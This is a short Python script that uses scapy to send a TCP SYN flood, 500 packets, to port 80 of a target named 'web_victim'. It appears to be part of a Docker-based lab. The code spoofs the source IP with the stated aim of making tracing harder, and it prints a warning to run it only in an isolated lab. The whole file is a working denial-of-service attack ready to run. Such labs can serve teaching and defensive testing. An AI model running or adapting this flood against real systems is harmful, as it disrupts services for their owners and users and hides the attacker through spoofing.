import sys
from scapy.all import IP, TCP, send

# Target is the service name defined in docker-compose.yml
TARGET_IP = 'web_victim'
TARGET_PORT = 80
PACKET_COUNT = 500

def syn_flood():
    print(f"[!] Starting SYN Flood on {TARGET_IP}:{TARGET_PORT}...")

    # Spoofing Source IP (to make tracing harder)
    source_ip = "10.0.0.10" 

    ip_layer = IP(src=source_ip, dst=TARGET_IP)
    # Set SYN flag ('S')
    tcp_layer = TCP(sport=65535, dport=TARGET_PORT, flags='S', seq=12345)

    packet = ip_layer / tcp_layer

    # Send packets with a warning to the user
    print("WARNING: Only run this in an isolated lab environment!")
    send(packet, count=PACKET_COUNT, verbose=0) 
    print(f"[+] Sent {PACKET_COUNT} packets. Attack complete.")

if __name__ == '__main__':
    syn_flood()